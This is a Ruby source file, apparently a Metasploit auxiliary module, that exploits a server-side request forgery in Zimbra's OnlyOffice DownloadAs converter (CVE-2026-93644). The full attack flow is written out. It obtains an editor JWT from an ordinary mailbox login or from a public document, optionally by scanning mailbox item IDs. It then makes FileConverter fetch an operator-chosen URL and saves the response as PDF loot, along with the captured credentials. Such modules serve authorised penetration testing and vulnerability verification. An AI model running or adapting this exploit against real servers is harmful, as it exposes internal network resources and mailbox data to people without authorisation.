# frozen_string_literal: true

##
# This module requires Metasploit: https://metasploit.com/download
# Current source: https://github.com/rapid7/metasploit-framework
##

require 'msf/core/exploit/remote/http/zimbra/loot'
require 'msf/core/exploit/remote/http/zimbra/only_office/download_as'

class MetasploitModule < Msf::Auxiliary
  include Msf::Exploit::Remote::HTTP::Zimbra::OnlyOffice::DownloadAs
  include Msf::Exploit::Remote::HTTP::Zimbra::Loot
  prepend Msf::Exploit::Remote::AutoCheck

  def initialize(info = {})
    super(
      update_info(
        info,
        'Name' => 'Zimbra OnlyOffice DownloadAs Response-Readable SSRF',
        'Description' => %q{
          This module uses an ordinary mailbox's editor JWT, or a guest JWT
          from an existing public document, to make OnlyOffice FileConverter
          fetch an unsigned HTTP(S) URL. The converted response is saved as PDF
          loot. The destination must return HTTP 200 content supported by the
          selected converter input format. The request uses GET and cannot set
          an authorization header or request body. Zimbra 10.1.16 through
          10.1.22 are affected; the exact introduced release is unknown and no
          public fix is known. Conversion jobs persist until normal expiry.
        },
        'Author' => ['Jonah Burgess'], # Vulnerability discovery and Metasploit module
        'License' => MSF_LICENSE,
        'References' => [
          ['CVE', '2026-93644'],
          ['URL', 'https://github.com/jburgess-r7/zimbra-vulnerability-tracker/blob/main/vulnerabilities/CVE-2026-93644.md']
        ],
        'DefaultOptions' => { 'RPORT' => 443, 'SSL' => true },
        'Notes' => {
          'Stability' => [CRASH_SAFE],
          'SideEffects' => [IOC_IN_LOGS, ARTIFACTS_ON_DISK],
          'Reliability' => []
        }
      )
    )
    register_options([
      OptEnum.new('MODE', [true, 'Source of the editor capability', 'AUTHENTICATED', %w[AUTHENTICATED GUEST]]),
      OptString.new('USERNAME', [false, 'Ordinary mailbox account for AUTHENTICATED mode']),
      OptString.new('PASSWORD', [false, 'Password for USERNAME']),
      OptString.new('PUBLIC_DOC', [false, 'Encoded locator from an existing public document URL']),
      OptString.new('PUBLIC_OWNER', [false, 'Exact mailbox to inspect when PUBLIC_DOC is not supplied']),
      OptInt.new('SCAN_MAX', [true, 'Highest mailbox item ID inspected for PUBLIC_OWNER', 1000]),
      OptString.new('SOURCE_URL', [true, 'HTTP(S) URL fetched from the FileConverter network context']),
      OptString.new('INPUT_FORMAT', [true, 'Source format understood by FileConverter', 'html']),
      OptInt.new('CONVERSION_TIMEOUT', [true, 'Seconds to wait for the converted PDF', 90])
    ])
  end

  def check
    reason = option_error
    return Exploit::CheckCode::Unknown(reason) if reason
    return Exploit::CheckCode::Unknown('Previous owned-document cleanup is still pending') if @cleanup_target

    if datastore['MODE'] == 'GUEST'
      editor = guest_context
      return Exploit::CheckCode::Unknown(display(editor[:reason])) unless editor[:status] == :success

      report_onlyoffice_service(nil)
      return Exploit::CheckCode::Detected('An existing public document yielded an anonymous OnlyOffice download capability')
    end

    begin
      authentication = authenticate
      return Exploit::CheckCode::Unknown(display(authentication[:reason])) unless authentication[:status] == :success

      info = zimbra_get_info(authentication[:token])
      return Exploit::CheckCode::Unknown(display(info[:reason])) unless info[:status] == :success

      route = zimbra_onlyoffice_probe_editor(authentication[:token])
      return Exploit::CheckCode::Unknown(display(route[:reason])) unless route[:status] == :success

      report_onlyoffice_service(info[:version])
      if info[:version]&.between?(Rex::Version.new('10.1.16'), Rex::Version.new('10.1.22'))
        return Exploit::CheckCode::Appears("The authenticated editor route is registered on affected #{info[:version]}")
      end

      Exploit::CheckCode::Detected('The authenticated OnlyOffice editor route is registered')
    ensure
      cleanup_owned_state
    end
  end

  def run
    reason = option_error
    fail_with(Failure::BadConfig, reason) if reason
    fail_with(Failure::BadConfig, 'Previous owned-document cleanup is still pending; settle it before another run') if @cleanup_target

    begin
      context = datastore['MODE'] == 'GUEST' ? guest_context : owned_context
      fail_for_result!(context, 'Editor capability')
      report_onlyoffice_service(context[:version])
      result = zimbra_onlyoffice_save_from_origin(context, source_url: datastore['SOURCE_URL'], input_format: datastore['INPUT_FORMAT'])
      fail_for_result!(result, 'DownloadAs conversion')
      @conversion_key = result[:key]
      print_status("Waiting for conversion #{@conversion_key}")
      result = zimbra_onlyoffice_conversion_pdf(context, @conversion_key, timeout: datastore['CONVERSION_TIMEOUT'])
      fail_for_result!(result, 'PDF retrieval')

      saved = zimbra_store_loot('zimbra.onlyoffice.ssrf', 'application/pdf', rhost, result[:data], 'converted-response.pdf', 'OnlyOffice-converted SSRF response', @onlyoffice_service)
      path = saved.fetch(:path)
      zimbra_print_loot_warning(saved)
      print_good("Saved #{result[:data].bytesize} converted bytes to #{path}")
      proof = 'An editor JWT retrieved the converted response to an unsigned operator-selected source URL'
      report_vuln(host: rhost, name: fullname, refs: references, info: proof, service: @onlyoffice_service)
      print_status("Conversion #{@conversion_key} remains until normal OnlyOffice expiry")
    ensure
      cleanup_owned_state
    end
  end

  def cleanup
    cleanup_owned_state
  ensure
    super
  end

  private

  def option_error
    error = zimbra_onlyoffice_source_url_error(datastore['SOURCE_URL'])
    return error if error
    return 'INPUT_FORMAT must be a lowercase alphanumeric extension' unless datastore['INPUT_FORMAT'].to_s.match?(/\A[a-z][a-z0-9]{0,15}\z/)
    return 'CONVERSION_TIMEOUT must be between 1 and 600' unless datastore['CONVERSION_TIMEOUT'].to_i.between?(1, 600)

    if datastore['MODE'] == 'AUTHENTICATED'
      return 'USERNAME and PASSWORD are required in AUTHENTICATED mode' if datastore['USERNAME'].blank? || datastore['PASSWORD'].blank?
      return 'PUBLIC_DOC and PUBLIC_OWNER apply only in GUEST mode' if datastore['PUBLIC_DOC'].present? || datastore['PUBLIC_OWNER'].present?
    else
      return 'Set exactly one of PUBLIC_DOC or PUBLIC_OWNER' unless datastore['PUBLIC_DOC'].present? ^ datastore['PUBLIC_OWNER'].present?
      return 'PUBLIC_DOC must be an encoded document locator' if datastore['PUBLIC_DOC'].present? && !datastore['PUBLIC_DOC'].match?(LOCATOR_PATTERN)
      return 'SCAN_MAX must be between 256 and 1,000,000' unless datastore['SCAN_MAX'].to_i.between?(256, 1_000_000)

      if datastore['PUBLIC_OWNER'].present?
        error = zimbra_account_name_error(datastore['PUBLIC_OWNER'], 'PUBLIC_OWNER')
        return error if error
      end
    end
    zimbra_loot_directory_error
  end

  def authenticate
    result = zimbra_authenticate(datastore['USERNAME'], datastore['PASSWORD'])
    return result unless result[:status] == :success

    @cleanup_target = target_context
    @auth_token = result[:token]
    @session_account = datastore['USERNAME']
    @session_created_at = Time.now.utc.iso8601
    service = report_soap_service(nil)
    service_data = { origin_type: :service, address: rhost, port: rport, service_name: 'zimbra-soap', protocol: 'tcp', access_level: 'user' }
    service_data[:service_id] = service.id if service
    store_valid_credential(user: datastore['USERNAME'], private: datastore['PASSWORD'], private_type: :password, proof: result[:http_code], service_data: service_data)
    result
  end

  def owned_context
    @cleanup_target = target_context
    authentication = authenticate
    return authentication unless authentication[:status] == :success

    @auth_token = authentication[:token]
    info = zimbra_get_info(@auth_token)
    return info unless info[:status] == :success
    return { status: :malformed, reason: 'GetInfoResponse omitted the original mailbox UUID' } unless zimbra_account_uuid?(info[:id])

    report_soap_service(info[:version])
    @owned_document = { name: "#{Rex::Text.rand_text_hex(24).downcase}.docx", data: zimbra_onlyoffice_docx(Rex::Text.rand_text_alphanumeric(32)) }
    receipt = zimbra_onlyoffice_document_recovery_record(@owned_document, account: info[:name], account_uuid: info[:id])
    begin
      saved = zimbra_store_loot('zimbra.onlyoffice.document.recovery', 'application/json', rhost, JSON.pretty_generate(receipt), 'zimbra-onlyoffice-document-recovery.json', 'OnlyOffice temporary-document recovery', @onlyoffice_service)
      @document_receipt = saved.fetch(:path)
      zimbra_print_loot_warning(saved)
    rescue IOError, SystemCallError => e
      elog('Could not save the OnlyOffice document recovery receipt', error: e)
      return { status: :bad_config, reason: 'Could not save the document recovery receipt; no upload was attempted' }
    end
    return { status: :bad_config, reason: 'The document recovery receipt was not saved; no upload was attempted' } if @document_receipt.blank?

    print_status("Temporary-document recovery receipt saved to #{@document_receipt}")
    created = zimbra_onlyoffice_create_document(@auth_token, state: @owned_document)
    return created unless created[:status] == :success

    editor = zimbra_onlyoffice_editor_context(created[:id], auth_token: @auth_token)
    return editor unless editor[:status] == :success
    return { status: :unexpected, reason: 'The owned document did not return the authenticated mailbox identity' } unless editor[:user_id] == info[:id]
    return { status: :no_access, reason: 'The editor JWT denies both download and print' } unless download_allowed?(editor)

    editor.merge(version: info[:version])
  end

  def guest_context
    locators = if datastore['PUBLIC_DOC'].present?
                 [datastore['PUBLIC_DOC']]
               else
                 result = zimbra_onlyoffice_public_documents(datastore['PUBLIC_OWNER'], max_id: datastore['SCAN_MAX'])
                 return result unless result[:status] == :success

                 result[:locators]
               end
    locators.each do |locator|
      editor = zimbra_onlyoffice_editor_context(locator)
      return editor unless %i[success not_found no_access].include?(editor[:status])

      return editor if editor[:status] == :success && editor[:user_id] == PUBLIC_ZID && download_allowed?(editor)
    end
    { status: :no_access, reason: 'No selected public document yielded a usable guest editor JWT' }
  end

  def download_allowed?(editor)
    permissions = editor[:permissions]
    permissions['download'] != false || permissions['print'] != false
  end

  def cleanup_owned_state
    return true unless @cleanup_target

    unless @cleanup_target == target_context
      print_warning('Pending Briefcase cleanup belongs to different target settings; restore them before retrying cleanup')
      return false
    end
    if @auth_token && @owned_document
      result = zimbra_onlyoffice_remove_document(@auth_token, state: @owned_document)
      unless result[:status] == :success
        print_warning("Temporary Briefcase document #{display(@owned_document[:name])} (item #{display(@owned_document[:id] || 'unknown')}) requires cleanup: #{display(result[:reason])}")
        print_warning("Settle the previous run using recovery receipt #{display(@document_receipt)} before starting another invocation") if @document_receipt
        return false
      end
      print_status("Deleted temporary Briefcase document #{result[:id]}") if result[:id]
      @owned_document = nil
    end
    @auth_token = nil if @auth_token && end_session(@auth_token)
    @cleanup_target = nil unless @auth_token || @owned_document
    if @cleanup_target.nil?
      @session_account = @session_created_at = @document_receipt = nil
    end
    @cleanup_target.nil?
  end

  def end_session(token)
    result = zimbra_onlyoffice_end_session(token)
    return true if result[:status] == :success

    print_warning("Mailbox session cleanup for #{display(@session_account)} (created #{display(@session_created_at)}): #{display(result[:reason])}")
    print_warning('If cleanup remains unresolved, revoke that session through supported account or administrator controls, or allow it to expire')
    false
  end

  def target_context
    [rhost, rport, ssl, vhost, target_uri.path]
  end

  def report_soap_service(version)
    report_application_service('zimbra-soap', normalize_uri(target_uri.path, 'service', 'soap'), version ? "Zimbra SOAP API #{version}" : 'Zimbra SOAP API')
  end

  def report_onlyoffice_service(version)
    @onlyoffice_service = report_application_service('zimbra-onlyoffice', normalize_uri(target_uri.path, 'zdocument'), version ? "Zimbra OnlyOffice proxy; Zimbra #{version}" : 'Zimbra OnlyOffice proxy')
  end

  def report_application_service(service_name, path, info)
    common = { host: rhost, port: rport, proto: 'tcp' }
    tcp = common.merge(name: 'tcp', parents: nil)
    web = ssl ? common.merge(name: 'https', parents: common.merge(name: 'ssl', parents: tcp)) : common.merge(name: 'http', parents: tcp)
    report_service(common.merge(name: service_name, info: info, resource: { uri: path }, parents: web))
  end

  def fail_for_result!(result, operation)
    return if result[:status] == :success

    reason = "#{operation}: #{display(result[:reason] || result[:status])}"
    case result[:status]
    when :unreachable
      fail_with(Failure::Unreachable, reason)
    when :bad_config
      fail_with(Failure::BadConfig, reason)
    when :auth_failed, :authentication_incomplete, :no_access
      fail_with(Failure::NoAccess, reason)
    when :timeout
      fail_with(Failure::TimeoutExpired, reason)
    when :not_found
      fail_with(Failure::NotFound, reason)
    else
      fail_with(Failure::UnexpectedReply, reason)
    end
  end

  def display(value)
    value.to_s.dump[1...-1]
  end
end
